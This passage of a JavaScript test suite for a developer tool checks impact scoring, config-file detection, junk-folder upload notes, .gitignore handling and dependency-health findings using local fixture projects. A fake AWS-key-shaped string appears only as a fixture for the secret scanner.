    fs.writeFileSync(path.join(bpr, 'src/server.js'), "const { cfg } = require('./config')\nfunction start() { return cfg() }\nmodule.exports = { start }\n")
    indexMod.buildProjectIndex(bpr)
    const map = indexMod.architectureMap(bpr)
    const entryPath = (map.nodes.find((n) => n.isEntry) || {}).path
    if (!entryPath) throw new Error('test project has no entry node: ' + JSON.stringify(map.nodes.map((n) => n.path)))

    const br = impact.blastRadius(bpr, [entryPath, 'src/util.js', 'src/brand-new.js'])
    if (Object.keys(br).length !== 3) throw new Error('blastRadius must key every requested path from ONE map build: ' + JSON.stringify(Object.keys(br)))
    // An entry point = high band + an entry-flavored plain-English summary.
    if (!br[entryPath].isEntry || br[entryPath].band !== 'high' || !/entry point/i.test(br[entryPath].summary)) throw new Error('entry not high: ' + JSON.stringify(br[entryPath]))
    // util.js is imported (config→util) → ≥1 dependent, 2-hop reach includes config's importer, not an entry.
    if (br['src/util.js'].dependents < 1 || br['src/util.js'].isEntry) throw new Error('util dependents wrong: ' + JSON.stringify(br['src/util.js']))
    if (br['src/util.js'].reach < 2) throw new Error('2-hop reach should climb config→server: ' + JSON.stringify(br['src/util.js']))
    // A brand-new / unindexed path → low + partial, and NEVER throws (node===undefined guard).
    const nw = br['src/brand-new.js']
    if (nw.dependents !== 0 || nw.band !== 'low' || !nw.partial) throw new Error('a new/unindexed file must be low+partial: ' + JSON.stringify(nw))
    // Dedup: a file importing the same target TWICE must count as ONE dependent, not two.
    fs.writeFileSync(path.join(bpr, 'src/dbl.js'), "const a = require('./util')\nconst b = require('./util')\nfunction d() { return a.u() + b.u() }\nmodule.exports = { d }\n")
    indexMod.buildProjectIndex(bpr)
    const br2 = impact.blastRadius(bpr, ['src/util.js'])
    if (br2['src/util.js'].dependents !== 2) throw new Error('util should have exactly 2 distinct dependents (config + dbl), double-import deduped: ' + JSON.stringify(br2['src/util.js']))
    // Wave 16: Wiring/Config Guard — a PURE curated matcher (no graph/IO). Well-known plumbing files
    // are flagged sensitive with a plain label; ordinary code files (and .env.example) are never flagged.
    const ca = impact.configAdvisory(['.env', 'package.json', 'package-lock.json', '.github/workflows/ci.yml', 'Dockerfile', 'src/db/migrations/001_init.sql', 'src/util.js', '.env.example', 'README.md'])
    for (const p of ['.env', 'package.json', 'package-lock.json', '.github/workflows/ci.yml', 'Dockerfile', 'src/db/migrations/001_init.sql'])
      if (!ca[p].sensitive || !ca[p].label || !ca[p].why) throw new Error('a plumbing file must be flagged sensitive with a label+why: ' + p + ' ' + JSON.stringify(ca[p]))
    for (const p of ['src/util.js', '.env.example', 'README.md'])
      if (ca[p].sensitive) throw new Error('an ordinary/example file must NOT be flagged as plumbing: ' + p)
    // Wave 16 review fix 1: DB-migration flag ONLY on real ORM/DB layouts — NOT any folder named "migrations".
    const cm = impact.configAdvisory(['prisma/migrations/20240101_init/migration.sql', 'db/migrate/001_create_users.rb', 'schema.prisma', 'src/features/migrations/MigrationWizard.tsx', 'src/migrations/reshapeData.ts'])
    for (const p of ['prisma/migrations/20240101_init/migration.sql', 'db/migrate/001_create_users.rb', 'schema.prisma'])
      if (!cm[p].sensitive || cm[p].label !== 'database migration') throw new Error('a real DB migration must be flagged: ' + p)
    for (const p of ['src/features/migrations/MigrationWizard.tsx', 'src/migrations/reshapeData.ts'])
      if (cm[p].sensitive) throw new Error('an app-domain "migrations" folder (not a DB schema change) must NOT get the data-loss warning: ' + p)
    // Wave 16 review fix 2: build-config matcher tolerates prefix + modern extensions; spares plain code.
    const cb = impact.configAdvisory(['electron.vite.config.ts', 'vite.config.mts', 'next.config.mjs', 'webpack.config.ts', 'tailwind.config.js', 'src/config.ts', 'src/vite-helper.ts'])
    for (const p of ['electron.vite.config.ts', 'vite.config.mts', 'next.config.mjs', 'webpack.config.ts', 'tailwind.config.js'])
      if (!cb[p].sensitive || cb[p].label !== 'build config') throw new Error('a build config (incl. electron.vite/modern ext) must be flagged: ' + p)
    for (const p of ['src/config.ts', 'src/vite-helper.ts'])
      if (cb[p].sensitive) throw new Error('ordinary code must NOT be flagged as build config: ' + p)
    return 'entry=high; importers deduped; 2-hop reach; new file low+partial; config-guard flags plumbing (env/manifest/lock/CI/Docker); DB-migration only on real ORM layouts; build-config tolerates electron.vite/modern ext; spares code + .env.example'
  })

  // ---- Sharper safety signals (Wave 22+): polyglot config guard, churn-weighted blast radius, LOW junk notes ----
  await step('Config Guard polyglot: non-JS manifests/lockfiles/mobile/server/infra flagged with a family "why"; look-alikes spared', async () => {
    const impact = require(path.join(WORKDIR, 'main', 'impact.js'))
    const want = {
      'go.mod': 'dependency list', 'go.sum': 'lockfile', 'Cargo.toml': 'dependency list', 'Cargo.lock': 'lockfile',
      'pyproject.toml': 'dependency list', 'requirements.txt': 'dependency list', 'requirements-dev.txt': 'dependency list', 'requirements/prod.txt': 'dependency list',
      'Pipfile': 'dependency list', 'Pipfile.lock': 'lockfile', 'poetry.lock': 'lockfile', 'Gemfile': 'dependency list', 'Gemfile.lock': 'lockfile',
      'composer.json': 'dependency list', 'composer.lock': 'lockfile', 'pom.xml': 'build config', 'android/build.gradle': 'build config', 'app/build.gradle.kts': 'build config',
      'src/App/App.csproj': 'build config', 'Shop.sln': 'build config', 'pubspec.yaml': 'dependency list', 'ios/Podfile': 'dependency list',
      'app.json': 'mobile app config', 'apps/mobile/app.json': 'mobile app config', 'eas.json': 'mobile app config',
      'android/app/src/main/AndroidManifest.xml': 'mobile app config', 'ios/Shop/Info.plist': 'mobile app config',
      'nginx.conf': 'web server config', 'deploy/nginx/site.conf': 'web server config', 'Caddyfile': 'web server config',
      'infra/main.tf': 'infrastructure config', 'k8s/deployment.yaml': 'deployment config', 'ops/kubernetes/service.yml': 'deployment config'
    }
    const got = impact.configAdvisory(Object.keys(want))
    for (const [p, label] of Object.entries(want)) {
      if (!got[p].sensitive || got[p].label !== label) throw new Error(`${p} must be flagged as "${label}": ${JSON.stringify(got[p])}`)
      if (!got[p].why || got[p].why.length < 30) throw new Error(`${p} needs a plain-English why: ${JSON.stringify(got[p])}`)
    }
    // The "why" is per family, not one recycled sentence.
    if (!/Go /.test(got['go.mod'].why) || !/Rust/.test(got['Cargo.toml'].why) || !/Python/.test(got['pyproject.toml'].why) || !/Ruby/.test(got['Gemfile'].why) || !/PHP/.test(got['composer.json'].why)) throw new Error('each language family must name itself in its why')
    if (!/Android/.test(got['android/app/src/main/AndroidManifest.xml'].why) || !/App Store/.test(got['ios/Shop/Info.plist'].why) || !/offline/.test(got['nginx.conf'].why) || !/live infrastructure/.test(got['infra/main.tf'].why)) throw new Error('mobile/server/infra whys must say what is at stake')
    if (new Set(Object.values(got).map((g) => g.why)).size < 14) throw new Error('expected a distinct why per family')
    // False-positive discipline: look-alikes are ordinary files.
    const spare = ['config/settings.yaml', 'docs/openapi.yml', 'src/data/app.json', 'public/app.json', 'src/server.conf', 'notes/requirements.md', 'src/go.mod.ts', 'src/gradle.ts', 'README.tf.md', 'src/kubernetes.ts', 'charts/values.yaml', 'src/Info.plist.tsx', 'src/podfile-helper.rb', 'requirementsx.txt']
    const sp = impact.configAdvisory(spare)
    for (const p of spare) if (sp[p].sensitive) throw new Error('a look-alike must NOT be flagged as plumbing: ' + p + ' ' + JSON.stringify(sp[p]))
    // The JS-world matchers still win where they applied before.
    const js = impact.configAdvisory(['package.json', 'k8s/package.json'])
    if (js['package.json'].label !== 'dependency list' || !/libraries and scripts/.test(js['package.json'].why)) throw new Error('package.json wording must be unchanged')
    return `${Object.keys(want).length} polyglot plumbing files flagged with family-specific whys; ${spare.length} look-alikes spared`
  })

  await step('Blast Radius churn: relied-on AND often-changed says so; leaf/quiet/no-git unchanged; slow git never delays', async () => {
    const impact = require(path.join(WORKDIR, 'main', 'impact.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const { execSync: x } = require('node:child_process')
    const cp = path.join(WORKDIR, 'churnproj')
    fs.mkdirSync(path.join(cp, 'src'), { recursive: true })
    fs.writeFileSync(path.join(cp, 'package.json'), JSON.stringify({ name: 'churn' }))
    fs.writeFileSync(path.join(cp, 'src/core.js'), 'function core() { return 1 }\nmodule.exports = { core }\n')
    for (const n of ['a', 'b', 'c', 'd']) fs.writeFileSync(path.join(cp, `src/${n}.js`), `const { core } = require('./core')\nfunction ${n}() { return core() }\nmodule.exports = { ${n} }\n`)
    fs.writeFileSync(path.join(cp, 'src/leaf.js'), 'function leaf() { return 2 }\nmodule.exports = { leaf }\n')
    indexMod.buildProjectIndex(cp)

    const plain = impact.blastRadius(cp, ['src/core.js', 'src/leaf.js'])
    if (plain['src/core.js'].band === 'low') throw new Error('fixture: core.js must be relied on: ' + JSON.stringify(plain['src/core.js']))
    if (plain['src/core.js'].busy || plain['src/core.js'].churn) throw new Error('no churn input → no churn fields')

    // Pure fold: churn only ADDS a sentence; counts/band are untouched.
    const hot = [{ file: 'src/core.js', commits: 9, churn: 120 }, { file: 'src/leaf.js', commits: 30, churn: 900 }]
    const w = impact.blastRadius(cp, ['src/core.js', 'src/leaf.js'], hot)
    const c = w['src/core.js']
    if (!c.busy || !/changed 9 times/.test(c.summary) || !c.summary.startsWith(plain['src/core.js'].summary)) throw new Error('relied-on + often-changed must say so, appended to the usual summary: ' + JSON.stringify(c))
    if (c.band !== plain['src/core.js'].band || c.reach !== plain['src/core.js'].reach || c.dependents !== plain['src/core.js'].dependents) throw new Error('churn must not move band/counts')
    if (c.churn.commits !== 9 || c.churn.churn !== 120) throw new Error('churn numbers must be carried: ' + JSON.stringify(c))
    // A busy LEAF (nothing relies on it) is ordinary work — summary unchanged, not flagged busy.
    if (w['src/leaf.js'].busy || w['src/leaf.js'].summary !== plain['src/leaf.js'].summary) throw new Error('a busy file nothing depends on must not get the warning: ' + JSON.stringify(w['src/leaf.js']))
    // A relied-on file changed only a little is not "frequently changed".
    const quiet = impact.blastRadius(cp, ['src/core.js'], [{ file: 'src/core.js', commits: 2, churn: 5 }])['src/core.js']
    if (quiet.busy || quiet.summary !== plain['src/core.js'].summary) throw new Error('2 commits is not frequent: ' + JSON.stringify(quiet))
    // Junk churn input never throws and changes nothing.
    for (const bad of [null, undefined, [], [null], [{ file: 5 }]])
      if (JSON.stringify(impact.blastRadius(cp, ['src/core.js'], bad)) !== JSON.stringify(plain['src/core.js'] && { 'src/core.js': plain['src/core.js'] })) throw new Error('bad churn input must equal the plain result: ' + JSON.stringify(bad))

    // No git → the async path is byte-identical to the plain result.
    const noGit = await impact.blastRadiusWithChurn(cp, ['src/core.js', 'src/leaf.js'])
    if (JSON.stringify(noGit) !== JSON.stringify(plain)) throw new Error('no git must leave Blast Radius unchanged: ' + JSON.stringify(noGit))

    // Real git history → REAL hotspots (project-relative) weight the summary end to end.
    x(`git -C "${cp}" init -q && git -C "${cp}" config user.email t@t.t && git -C "${cp}" config user.name T && git -C "${cp}" add -A && git -C "${cp}" commit -qm init`, { shell: '/bin/bash' })
    for (let i = 0; i < 5; i++) {
      fs.writeFileSync(path.join(cp, 'src/core.js'), `function core() { return ${i + 2} }\nmodule.exports = { core }\n`)
      x(`git -C "${cp}" commit -qam "edit ${i}"`, { shell: '/bin/bash' })
    }
    const real = await impact.blastRadiusWithChurn(cp, ['src/core.js', 'src/a.js'], { getChurn: undefined, waitMs: 20000 })
    if (!real['src/core.js'].busy || !/changed 6 times/.test(real['src/core.js'].summary)) throw new Error('real git churn (6 commits) must reach the summary: ' + JSON.stringify(real['src/core.js']))
    if (real['src/a.js'].busy) throw new Error('a.js changed once — not busy: ' + JSON.stringify(real['src/a.js']))

    // Never delays Apply: a git read that hangs is abandoned after waitMs and the plain result comes back.
    const t0 = Date.now()
    const slow = await impact.blastRadiusWithChurn(cp, ['src/core.js'], { getChurn: () => new Promise(() => {}), waitMs: 60 })
    const took = Date.now() - t0
    if (took > 1500) throw new Error('a hung git read must not hold Blast Radius up: ' + took + 'ms')
    if (slow['src/core.js'].busy || slow['src/core.js'].summary !== plain['src/core.js'].summary) throw new Error('timed-out churn must fall back to the plain result')
    // A git reader that throws/rejects is swallowed too.
    const boom = await impact.blastRadiusWithChurn(cp, ['src/core.js'], { getChurn: () => Promise.reject(new Error('git exploded')) })
    const boom2 = await impact.blastRadiusWithChurn(cp, ['src/core.js'], { getChurn: () => { throw new Error('sync boom') } })
    if (boom['src/core.js'].summary !== plain['src/core.js'].summary || boom2['src/core.js'].summary !== plain['src/core.js'].summary) throw new Error('a failing git read must fall back to the plain result')
    return `busy = relied-on + >=5 commits (appended sentence, band untouched); leaf/quiet/no-git/bad-input unchanged; real git e2e; hung git abandoned in ${took}ms`
  })

  await step('Upload-Safety junk: unignored junk folders/.DS_Store/*.log → LOW notes that never fail the gate, redden Ship-Readiness or count as security problems', async () => {
    const sec = require(path.join(WORKDIR, 'main', 'security.js'))
    const { buildActionPlan, buildShipReadiness, kindProblemCount, securityProblems, fixInstruction } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const { buildComplianceReport } = require(path.join(WORKDIR, 'main', 'compliance.js'))
    const jp = path.join(WORKDIR, 'junkproj')
    const mk = (rel, body = 'x\n') => { fs.mkdirSync(path.dirname(path.join(jp, rel)), { recursive: true }); fs.writeFileSync(path.join(jp, rel), body) }
    mk('package.json', '{"name":"junk"}')
    // Mark the fixture as its OWN git top: the suite's work folder sits inside the Studio repo, whose
    // .gitignore (node_modules, dist, *.log…) would otherwise legitimately cover this junk.
    fs.mkdirSync(path.join(jp, '.git'), { recursive: true })
    mk('src/app.js', 'module.exports = 1\n')
    mk('node_modules/lib/index.js')
    mk('dist/bundle.js')
    mk('.next/cache/x')
    mk('.venv/pyvenv.cfg')
    mk('tools/__pycache__/a.pyc')
    mk('.DS_Store')
    mk('src/.DS_Store')
    mk('debug.log')
    mk('build/icon.icns') // hand-made packaging resources: a `build` folder that MUST be uploaded
    mk('web/build/static/main.js') // a generated `build` folder

    // Presence (no .gitignore involved): junk dirs are found but never walked into.
    const junk = sec.findJunk(jp)
    for (const d of ['node_modules', 'dist', '.next', '.venv', 'tools/__pycache__', 'web/build']) if (!junk.dirs.includes(d)) throw new Error('junk folder not found: ' + d + ' ' + JSON.stringify(junk.dirs))
    if (junk.dirs.includes('build')) throw new Error('a build/ folder holding only packaging resources is not junk: ' + JSON.stringify(junk.dirs))
    if (junk.dirs.some((d) => /node_modules\/|dist\//.test(d))) throw new Error('must not descend into a junk folder')
    if (junk.dsStore.length !== 2 || junk.logs.join() !== 'debug.log') throw new Error('.DS_Store/log presence wrong: ' + JSON.stringify(junk))

    // No .gitignore → everything is a LOW note; the gate still PASSES.
    const r1 = sec.scanProject(jp)
    const low1 = r1.findings.filter((f) => f.severity === 'low')
    if (low1.length !== 8) throw new Error('expected 6 folder notes + 1 .DS_Store group + 1 log group: ' + JSON.stringify(low1.map((f) => f.file)))
    if (r1.findings.some((f) => f.severity !== 'low')) throw new Error('fixture must have no real problems: ' + JSON.stringify(r1.findings))
    if (!low1.every((f) => /would (also )?be uploaded/.test(f.message) && /\.gitignore/.test(f.message))) throw new Error('every note must say it would be uploaded + point at .gitignore: ' + JSON.stringify(low1.map((f) => f.message)))
    if (!low1.some((f) => f.file === 'node_modules' && /"node_modules\/"/.test(f.message))) throw new Error('node_modules note must name the line to add')
    if (!low1.some((f) => /^2 \.DS_Store files/.test(f.message))) throw new Error('.DS_Store files must be ONE grouped note: ' + JSON.stringify(low1.map((f) => f.message)))
    if (r1.ok !== true) throw new Error('low notes alone must not fail the gate (ok must stay true)')
    if (!/^Looks safe to ship/.test(r1.verdict) || !/8 tidy-up notes/.test(r1.verdict) || /Fix \d+ thing|Do NOT ship/.test(r1.verdict)) throw new Error('verdict must stay clean and mention the notes: ' + r1.verdict)
    if (r1.findingsTotal !== 8) throw new Error('notes are still listed/counted as findings shown: ' + r1.findingsTotal)

    // Ship-Readiness + Action Plan: low notes are invisible to both.
    const sig = { security: r1 }
    const plan = buildActionPlan(sig)
    if (plan.items.length !== 0) throw new Error('a low note must add NO Action Plan item: ' + JSON.stringify(plan.items))
    const ship = buildShipReadiness(plan, sig)
    if (ship.band !== 'green') throw new Error('low notes alone must leave Ship-Readiness GREEN, got ' + ship.band + ': ' + ship.verdict)
    if (kindProblemCount('security', sig) !== 0 || securityProblems(r1).length !== 0) throw new Error('low notes must not count as security problems')

    // Mixed with a real problem: severity/count come from the real one only, and lows sort last.
    mk('src/keys.js', "const k = 'AKIA" + "ABCDEFGHIJKLMNOP'\n")
    const r2 = sec.scanProject(jp)
    if (r2.ok || !/^Do NOT ship yet — 1 thing to fix/.test(r2.verdict) || !/8 tidy-up notes/.test(r2.verdict)) throw new Error('verdict must count only the real problem: ' + r2.verdict)
    if (r2.findings[0].severity !== 'critical' || r2.findings[r2.findings.length - 1].severity !== 'low') throw new Error('lows must sort after real problems')
    const plan2 = buildActionPlan({ security: r2 })
    if (plan2.items.length !== 1 || plan2.items[0].severity !== 'critical' || !/Fix 1 security issue /.test(plan2.items[0].title)) throw new Error('the security item must count ONLY the real problem: ' + JSON.stringify(plan2.items))
    if (kindProblemCount('security', { security: r2 }) !== 1) throw new Error('problem count must exclude lows')
    if (/node_modules|\.DS_Store|debug\.log/.test(fixInstruction(plan2.items[0], { security: r2 }))) throw new Error('Fix-with-AI must not be pointed at junk notes')
    // A low-only report next to a hand-built medium baseline: the plan's "worst" floor must not invent an item.
    const lowOnly = { security: { ok: true, verdict: '', filesScanned: 1, findings: [{ severity: 'low', file: 'dist', line: 0, message: 'm' }], coverage: { read: 1, capped: false, reasons: [] }, findingsTotal: 1 } }
    if (buildActionPlan(lowOnly).items.length !== 0 || buildShipReadiness(buildActionPlan(lowOnly), lowOnly).band !== 'green') throw new Error('a synthetic low-only report must stay green with an empty plan')
    // Compliance report prints the low rows with their real severity (no crash on the new value).
    const md = buildComplianceReport('junk', 0, r2, [], [])
    if (!/\| low \| node_modules \|/.test(md) || !/\| critical \| src\/keys\.js \|/.test(md)) throw new Error('compliance table must carry low + critical rows')
    fs.rmSync(path.join(jp, 'src/keys.js'))

    // .gitignore covers them → the notes disappear (this is what makes the check non-vacuous both ways).
    mk('.gitignore', 'node_modules/\ndist\n/.next\n.venv/\n__pycache__/\nbuild/\n.DS_Store\n*.log\n')
    const r3 = sec.scanProject(jp)
    if (r3.findings.length !== 0 || !r3.ok || /tidy-up/.test(r3.verdict)) throw new Error('ignored junk must not be flagged: ' + JSON.stringify(r3.findings) + ' ' + r3.verdict)
    // Partly ignored → only the uncovered ones remain.
    mk('.gitignore', 'node_modules/\n')
    const r4 = sec.scanProject(jp).findings.map((f) => f.file)
    if (r4.includes('node_modules') || !r4.includes('dist') || !r4.includes('debug.log')) throw new Error('only uncovered junk should remain: ' + JSON.stringify(r4))

    // Pure fold: folder cap → one "N more" row; the secret scanner itself never emits low.
    const many = sec.junkFindings('', { dirs: Array.from({ length: 11 }, (_, i) => `pkg${i}/node_modules`), dsStore: [], logs: [] })
    if (many.length !== 9 || !/^3 more generated folders/.test(many[8].message)) throw new Error('folder notes must cap at 8 + one "N more" row: ' + JSON.stringify(many.map((m) => m.message)))
    if (sec.junkFindings('', { dirs: [], dsStore: [], logs: [] }).length !== 0) throw new Error('no junk → no notes')
    if (sec.scanLines(["const k = 'AKIA" + "ABCDEFGHIJKLMNOP'"]).some((f) => f.severity === 'low')) throw new Error('a secret is never low')
    return '8 LOW notes (6 folders + grouped .DS_Store + grouped logs); gate ok + green + empty plan; mixed → counts only the real problem; .gitignore clears them; packaging build/ spared; folder cap'
  })

  await step('Sharper safety signals (review): Angular app.config + non-web conf.d spared; build-scripts folder spared; parent-repo .gitignore + **/x/** honoured; compliance counts notes apart', async () => {
    const impact = require(path.join(WORKDIR, 'main', 'impact.js'))
    const sec = require(path.join(WORKDIR, 'main', 'security.js'))
    const { buildComplianceReport } = require(path.join(WORKDIR, 'main', 'compliance.js'))
    // 1. Config Guard: app.config.* follows the same folder rule as app.json; conf.d belongs to other programs too.
    const cg = impact.configAdvisory(['src/app/app.config.ts', 'app.config.ts', 'apps/mobile/app.config.js', 'supervisor/conf.d/worker.conf', 'docker/php/conf.d/opcache.conf', 'conf.d/default.conf', 'docker/nginx/conf.d/default.conf', 'apache/sites-enabled/000.conf'])
    if (cg['src/app/app.config.ts'].sensitive) throw new Error("Angular's src/app/app.config.ts is ordinary code, not a mobile store config: " + JSON.stringify(cg['src/app/app.config.ts']))
    for (const p of ['app.config.ts', 'apps/mobile/app.config.js']) if (cg[p].label !== 'mobile app config') throw new Error('a real Expo app.config must still be flagged: ' + p)
    for (const p of ['supervisor/conf.d/worker.conf', 'docker/php/conf.d/opcache.conf']) if (cg[p].sensitive) throw new Error('a non-web-server conf.d file must not be called web server config: ' + p)
    for (const p of ['conf.d/default.conf', 'docker/nginx/conf.d/default.conf', 'apache/sites-enabled/000.conf']) if (cg[p].label !== 'web server config') throw new Error('a web-server conf must still be flagged: ' + p)

    const mkAt = (root, rel, body = 'x\n') => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), body) }
    // 2. A build/ folder of hand-written build SCRIPTS is not junk; a real web build still is.
    const sp = path.join(WORKDIR, 'buildscripts')
    mkAt(sp, 'package.json', '{"name":"bs"}')
    for (const f of ['build/webpack.config.js', 'build/build.js', 'build/utils.js', 'build/style.css', 'build/lib/helpers.js']) mkAt(sp, f)
    mkAt(sp, 'web/build/index.html')
    mkAt(sp, 'site/build/main.3f2a1b9c.js')
    mkAt(sp, 'py/build/lib.macosx-11-arm64/x.txt')
    const jb = sec.findJunk(sp).dirs
    if (jb.includes('build')) throw new Error('a build/ folder of build scripts must NOT be called generated output: ' + JSON.stringify(jb))
    for (const d of ['web/build', 'site/build', 'py/build']) if (!jb.includes(d)) throw new Error('a generated build folder must still be found: ' + d + ' ' + JSON.stringify(jb))

    // 3. A project opened INSIDE a bigger git project is covered by the .gitignore above it.
    const mono = path.join(WORKDIR, 'monorepo')
    const sub = path.join(mono, 'apps', 'web')
    fs.mkdirSync(path.join(mono, '.git'), { recursive: true }) // only the marker is needed — nothing runs git here
    mkAt(mono, '.gitignore', 'node_modules/\n/apps/web/dist\n*.log\n')
    mkAt(sub, 'package.json', '{"name":"web"}')
    mkAt(sub, 'node_modules/a/index.js')
    mkAt(sub, 'dist/bundle.js')
    mkAt(sub, 'run.log')
    mkAt(sub, '.next/x')
    const rs = sec.scanProject(sub).findings.filter((f) => f.severity === 'low').map((f) => f.file)
    if (rs.join() !== '.next') throw new Error('junk the parent .gitignore covers must not be flagged; only .next is uncovered: ' + JSON.stringify(rs))
    const outer = sec.outerIgnores(sub)
    if (outer.length !== 1 || outer[0].prefix !== 'apps/web') throw new Error('outerIgnores must find the repo-root .gitignore with the folder prefix: ' + JSON.stringify(outer))
    // Non-vacuous: without the parent's rules the same junk IS flagged.
    if (sec.junkFindings('', { dirs: ['node_modules', 'dist'], dsStore: [], logs: ['run.log'] }).length !== 3) throw new Error('fixture: with no ignore rules all three must be flagged')
    if (sec.junkFindings('', { dirs: ['node_modules', 'dist'], dsStore: [], logs: ['run.log'] }, outer).length !== 0) throw new Error('the parent rules must clear all three')
    // The opened folder is itself the git top → folders above it govern nothing.
    if (sec.outerIgnores(mono).length !== 0) throw new Error('a git top-level folder has no outer .gitignore')
    // Not inside any git project → a stray .gitignore in a parent folder is NOT honoured.
    const loose = fs.mkdtempSync(path.join(os.tmpdir(), 'studio-loose-'))
    mkAt(loose, '.gitignore', 'node_modules/\n')
    mkAt(loose, 'proj/node_modules/a.js')
    if (sec.outerIgnores(path.join(loose, 'proj')).length !== 0) throw new Error('no git project above → no outer rules')
    if (!sec.scanProject(path.join(loose, 'proj')).findings.some((f) => f.severity === 'low' && f.file === 'node_modules')) throw new Error('outside a git project the junk must still be flagged')
    fs.rmSync(loose, { recursive: true, force: true })

    // 4. "**/name/**" keeps its any-depth meaning (it was read as root-only).
    if (sec.junkFindings('**/node_modules/**\n', { dirs: ['node_modules', 'pkg/sub/node_modules'], dsStore: [], logs: [] }).length !== 0) throw new Error('**/node_modules/** must cover nested node_modules')
    if (sec.scanIgnore('**/secrets/*.pem\n', ['a/b/secrets/k.pem', 'secrets/k.pem']).length !== 0) throw new Error('**/dir/file must match at any depth')
    if (sec.scanIgnore('**/secrets/*.pem\n', ['a/other/k.pem']).length !== 1) throw new Error('**/dir/file must not match a different folder')
    // Unchanged: a root-anchored rule still does not reach a nested copy.
    if (sec.junkFindings('/node_modules\n', { dirs: ['node_modules', 'pkg/node_modules'], dsStore: [], logs: [] }).map((f) => f.file).join() !== 'pkg/node_modules') throw new Error('/node_modules covers only the root one')

    // 5. Compliance report: tidy-up notes are not counted as findings.
    const rep = (findings) => ({ ok: true, verdict: 'v', filesScanned: 2, findings, findingsTotal: findings.length, coverage: { read: 2, capped: false, reasons: [] } })
    const low = { severity: 'low', file: 'dist', line: 0, message: 'm' }
    const md1 = buildComplianceReport('p', 0, rep([low, low]), [], [])
    if (!/Findings: 0 · Tidy-up notes \(not security problems\): 2/.test(md1)) throw new Error('low-only report must read Findings: 0 + notes: ' + (md1.match(/Files scanned.*/) || [''])[0])
    const md2 = buildComplianceReport('p', 0, rep([{ severity: 'high', file: 'a.js', line: 1, message: 'm' }, low]), [], [])
    if (!/Findings: 1 · Tidy-up notes \(not security problems\): 1/.test(md2)) throw new Error('mixed report must count them apart: ' + (md2.match(/Files scanned.*/) || [''])[0])
    const md3 = buildComplianceReport('p', 0, rep([{ severity: 'high', file: 'a.js', line: 1, message: 'm' }]), [], [])
    if (!/Findings: 1\s*$/m.test(md3) || /Tidy-up/.test(md3)) throw new Error('no notes → the line is as before: ' + (md3.match(/Files scanned.*/) || [''])[0])
    return 'Angular app.config + supervisor/php conf.d spared; build-scripts folder spared, real builds found; parent-repo .gitignore honoured (not outside git); **/x/** any depth; compliance counts notes apart'
  })

  await step('Dependency Health: unpinned/duplicate/unused/phantom/no-lockfile; honest wording; malformed ok', async () => {
    const dep = require(path.join(WORKDIR, 'main', 'dependency.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    // Pure analyzeManifest — no fs/index needed.
    const pkg = JSON.stringify({
      dependencies: { react: '^18.0.0', lodash: '*', 'left-pad': '1.0.0', 'unused-lib': '2.0.0', 'my-pkg': 'workspace:*', '@types/node': '^20' },
      devDependencies: { react: '^18.0.0', vite: '^5' }
    })
    const imported = new Set(['react', 'left-pad', 'phantom-lib'])
    const f = dep.analyzeManifest(pkg, null, imported) // null = NO lockfile
    const has = (kind, p) => f.some((x) => x.kind === kind && (p === undefined || x.package === p))
    if (!has('no-lockfile')) throw new Error('missing no-lockfile finding: ' + JSON.stringify(f))
    if (!f.some((x) => x.kind === 'unpinned' && x.package === 'lodash' && x.severity === 'high')) throw new Error("wildcard '*' must be a high unpinned finding")
    if (!has('duplicate', 'react')) throw new Error('react in deps+devDeps must be a duplicate')
    if (!has('unused', 'unused-lib')) throw new Error('declared-but-unused dep must be flagged')
    if (!has('phantom', 'phantom-lib')) throw new Error('imported-but-undeclared must be a phantom')
    if (f.some((x) => x.package === 'my-pkg')) throw new Error('workspace: spec must NOT be flagged (intentional non-semver)')
    if (f.some((x) => x.kind === 'unused' && x.package === '@types/node')) throw new Error('@types/* must be excluded from the unused check')
    // An implicit-runtime shim (tslib) in dependencies but not statically imported must NOT be "unused".
    const withShim = dep.analyzeManifest(JSON.stringify({ dependencies: { tslib: '2.0.0', 'genuinely-unused': '1.0.0' } }), '{}', new Set())
    if (withShim.some((x) => x.kind === 'unused' && x.package === 'tslib')) throw new Error('implicit-runtime tslib must not be flagged unused')
    if (!withShim.some((x) => x.kind === 'unused' && x.package === 'genuinely-unused')) throw new Error('a real unused dep should still be flagged')
    // Honesty guardrail: never a CVE / vulnerable / out-of-date / malware claim.
    if (f.some((x) => /\bCVE\b|vulnerab|out of date|malware/i.test(x.message))) throw new Error('dependency wording over-claims a security threat')

    // WITH a lockfile, a ^ range is locked → NOT unpinned; a wildcard still is.
    const f2 = dep.analyzeManifest(JSON.stringify({ dependencies: { react: '^18', lodash: '*' } }), '{"lockfileVersion":3}', new Set(['react', 'lodash']))
    if (f2.some((x) => x.kind === 'unpinned' && x.package === 'react')) throw new Error('a ^ range with a lockfile must NOT be flagged unpinned')
    if (!f2.some((x) => x.kind === 'unpinned' && x.package === 'lodash')) throw new Error('a wildcard is unpinned even with a lockfile')
    if (f2.some((x) => x.kind === 'no-lockfile')) throw new Error('no-lockfile must not fire when a lockfile is present')

    // False-positive guards (review-confirmed): peerDeps count as declared; node builtins + config
    // plugins aren't phantom/unused.
    if (dep.analyzeManifest(JSON.stringify({ peerDependencies: { react: '>=17' } }), '{}', new Set(['react'])).some((x) => x.kind === 'phantom')) throw new Error('a peerDependency import must not be a phantom')
    if (dep.analyzeManifest('{}', '{}', new Set(['constants'])).some((x) => x.kind === 'phantom')) throw new Error("node builtin 'constants' must not be a phantom")
    if (dep.analyzeManifest(JSON.stringify({ dependencies: { 'eslint-plugin-react': '1.0.0' } }), '{}', new Set()).some((x) => x.kind === 'unused')) throw new Error('a config-loaded plugin must not be flagged unused')
    // Malformed package.json → calm, no throw.
    if (dep.analyzeManifest('{ not json at all', null, new Set()).length !== 0) throw new Error('malformed manifest should yield no findings, not throw')

    // End-to-end dependencyAudit over a real project (index gives the imported set).
    const dpj = path.join(WORKDIR, 'depproj')
    fs.mkdirSync(path.join(dpj, 'src'), { recursive: true })
    fs.writeFileSync(path.join(dpj, 'package.json'), JSON.stringify({ dependencies: { 'used-lib': '1.2.3', 'ghost-lib': '1.0.0' } }))
    fs.writeFileSync(path.join(dpj, 'src/app.js'), "const u = require('used-lib')\nconst n = require('not-declared')\nfunction go() { return u(n) }\nmodule.exports = { go }\n")
